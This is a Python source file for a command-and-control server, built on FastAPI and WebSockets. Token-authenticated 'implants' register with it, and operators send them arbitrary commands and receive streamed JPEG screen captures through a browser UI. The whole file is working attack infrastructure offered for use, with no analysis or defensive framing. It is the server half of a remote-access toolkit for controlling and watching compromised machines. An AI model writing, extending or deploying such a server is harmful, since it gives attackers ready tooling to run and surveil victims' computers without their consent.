#!/usr/bin/env python3
"""
C2 Server — FastAPI + uvicorn
Routes: GET / (operator UI), GET /implants, WS /op (operator), WS /ws (agent)
"""

import os
import json
import uuid
import asyncio
import secrets
import base64
from pathlib import Path
from typing import Dict, Set, Optional, Any
from dataclasses import dataclass, field
from datetime import datetime

from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Request
from fastapi.responses import HTMLResponse, FileResponse
from fastapi.staticfiles import StaticFiles
import uvicorn


TOKEN_FILE = Path("server/token.txt")
TOKEN_FILE.parent.mkdir(exist_ok=True)


def load_or_create_token() -> str:
    if TOKEN_FILE.exists():
        return TOKEN_FILE.read_text().strip()
    token = secrets.token_urlsafe(32)
    TOKEN_FILE.write_text(token)
    return token


TOKEN = load_or_create_token()


@dataclass
class Implant:
    id: str
    ws: WebSocket
    info: dict = field(default_factory=dict)
    monitors: list = field(default_factory=list)
    connected_at: datetime = field(default_factory=datetime.utcnow)
    last_seen: datetime = field(default_factory=datetime.utcnow)
    streaming: bool = False
    stream_monitor: Optional[int] = None
    stream_fps: int = 10
    stream_quality: int = 80
    cwd: str = ""


@dataclass
class Operator:
    ws: WebSocket
    attached_implant: Optional[str] = None
    pending: Dict[str, asyncio.Future] = field(default_factory=dict)


implants: Dict[str, Implant] = {}
operators: Dict[str, Operator] = {}
implant_lock = asyncio.Lock()
operator_lock = asyncio.Lock()


async def broadcast_operators(event: dict):
    """Broadcast event to all operators."""
    dead = []
    for op_id, op in operators.items():
        try:
            await op.ws.send_text(json.dumps(event))
        except Exception:
            dead.append(op_id)
    for op_id in dead:
        operators.pop(op_id, None)


async def notify_implant_online(implant_id: str, info: dict):
    await broadcast_operators({
        "event": "implant_online",
        "implant_id": implant_id,
        "info": info
    })


async def notify_implant_offline(implant_id: str):
    await broadcast_operators({
        "event": "implant_offline",
        "implant_id": implant_id
    })


async def forward_binary_to_operators(implant_id: str, data: bytes):
    """Forward binary frame (JPEG) to operators attached to this implant."""
    for op_id, op in operators.items():
        if op.attached_implant == implant_id:
            try:
                await op.ws.send_bytes(data)
            except Exception:
                pass


app = FastAPI(title="C2 Server")


@app.get("/")
async def index():
    return FileResponse("server/ui.html")


@app.get("/implants")
async def list_implants():
    return {
        "implants": [
            {
                "id": imp.id,
                "info": imp.info,
                "connected_at": imp.connected_at.isoformat(),
                "last_seen": imp.last_seen.isoformat(),
                "streaming": imp.streaming
            }
            for imp in implants.values()
        ]
    }


async def handle_agent_ws(ws: WebSocket):
    """Handle agent WebSocket connection."""
    await ws.accept()
    print("Agent connection accepted")

    # First frame must be hello with token
    try:
        hello = await asyncio.wait_for(ws.receive_text(), timeout=5.0)
        print(f"Received hello: {hello}")
        msg = json.loads(hello)
    except Exception as e:
        print(f"Hello error: {e}")
        await ws.close(code=4001, reason="hello timeout")
        return

    if msg.get("op") != "hello" or msg.get("args", {}).get("token") != TOKEN:
        print(f"Invalid token: {msg.get('args', {}).get('token')} vs {TOKEN}")
        await ws.close(code=4001, reason="invalid token")
        return

    implant_id = msg.get("args", {}).get("id", str(uuid.uuid4())[:8])
    info = msg.get("args", {}).get("info", {})
    monitors = msg.get("args", {}).get("monitors", [])
    cwd = msg.get("args", {}).get("cwd", "")

    implant = Implant(
        id=implant_id,
        ws=ws,
        info=info,
        monitors=monitors,
        cwd=cwd
    )

    async with implant_lock:
        implants[implant_id] = implant

    print(f"Implant registered: {implant_id}")
    await notify_implant_online(implant_id, info)

    # Acknowledge hello
    try:
        await ws.send_text(json.dumps({"op": "hello_ack", "id": msg.get("id"), "ok": True, "implant_id": implant_id}))
        print(f"Sent hello_ack to {implant_id}")
    except Exception as e:
        print(f"Failed to send hello_ack: {e}")

    try:
        while True:
            msg = await ws.receive()
            implant.last_seen = datetime.utcnow()

            if "text" in msg:
                await handle_agent_text(implant_id, msg["text"])
            elif "bytes" in msg:
                await handle_agent_binary(implant_id, msg["bytes"])
    except WebSocketDisconnect:
        print(f"Agent {implant_id} disconnected")
    except Exception as e:
        print(f"Agent {implant_id} error: {e}")
    finally:
        async with implant_lock:
            implants.pop(implant_id, None)
        await notify_implant_offline(implant_id)


async def handle_agent_text(implant_id: str, text: str):
    """Handle text frame from agent (command results)."""
    try:
        msg = json.loads(text)
    except Exception:
        return

    op_id = msg.get("id")
    if not op_id:
        return

    # Find operator with this pending future
    for op in operators.values():
        fut = op.pending.pop(op_id, None)
        if fut and not fut.done():
            fut.set_result(msg)
            break


async def handle_agent_binary(implant_id: str, data: bytes):
    """Handle binary frame from agent (JPEG screen)."""
    await forward_binary_to_operators(implant_id, data)


async def handle_operator_ws(ws: WebSocket):
    """Handle operator WebSocket connection."""
    await ws.accept()

    op_id = str(uuid.uuid4())[:8]
    operator = Operator(ws=ws)

    async with operator_lock:
        operators[op_id] = operator

    # Send initial implant list
    await ws.send_text(json.dumps({
        "event": "implants_list",
        "implants": [
            {
                "id": imp.id,
                "info": imp.info,
                "connected_at": imp.connected_at.isoformat(),
                "last_seen": imp.last_seen.isoformat(),
                "streaming": imp.streaming
            }
            for imp in implants.values()
        ]
    }))

    try:
        while True:
            msg = await ws.receive()

            if "text" in msg:
                await handle_operator_text(op_id, msg["text"])
            elif "bytes" in msg:
                await handle_operator_binary(op_id, msg["bytes"])
    except WebSocketDisconnect:
        pass
    except Exception:
        pass
    finally:
        async with operator_lock:
            operators.pop(op_id, None)


async def handle_operator_text(op_id: str, text: str):
    """Handle text frame from operator (commands)."""
    operator = operators.get(op_id)
    if not operator:
        return

    try:
        msg = json.loads(text)
    except Exception:
        return

    event = msg.get("event")

    if event == "attach":
        implant_id = msg.get("implant_id")
        if implant_id in implants:
            operator.attached_implant = implant_id
            await operator.ws.send_text(json.dumps({
                "event": "attached",
                "implant_id": implant_id,
                "info": implants[implant_id].info,
                "monitors": implants[implant_id].monitors
            }))

    elif event == "detach":
        operator.attached_implant = None
        await operator.ws.send_text(json.dumps({"event": "detached"}))

    elif event == "command":
        implant_id = msg.get("implant_id")
        op = msg.get("op")
        args = msg.get("args", {})
        cmd_id = msg.get("id", str(uuid.uuid4()))

        implant = implants.get(implant_id)
        if not implant:
            await operator.ws.send_text(json.dumps({
                "id": cmd_id,
                "ok": False,
                "error": "implant not found"
            }))
            return

        # Create future for response
        fut = asyncio.get_event_loop().create_future()
        operator.pending[cmd_id] = fut

        # Send command to agent
        try:
            await implant.ws.send_text(json.dumps({
                "op": op,
                "id": cmd_id,
                "args": args
            }))
        except Exception:
            operator.pending.pop(cmd_id, None)
            await operator.ws.send_text(json.dumps({
                "id": cmd_id,
                "ok": False,
                "error": "send failed"
            }))
            return

        # Wait for response with timeout
        try:
            result = await asyncio.wait_for(fut, timeout=30.0)
            await operator.ws.send_text(json.dumps(result))
        except asyncio.TimeoutError:
            operator.pending.pop(cmd_id, None)
            await operator.ws.send_text(json.dumps({
                "id": cmd_id,
                "ok": False,
                "error": "timeout"
            }))


async def handle_operator_binary(op_id: str, data: bytes):
    """Handle binary frame from operator (not used currently)."""
    pass


@app.websocket("/ws")
async def agent_ws(ws: WebSocket):
    await handle_agent_ws(ws)


@app.websocket("/op")
async def operator_ws(ws: WebSocket):
    await handle_operator_ws(ws)


if __name__ == "__main__":
    print(f"Token: {TOKEN}")
    print(f"Token saved to: {TOKEN_FILE}")
    uvicorn.run(app, host="0.0.0.0", port=8080, log_level="info")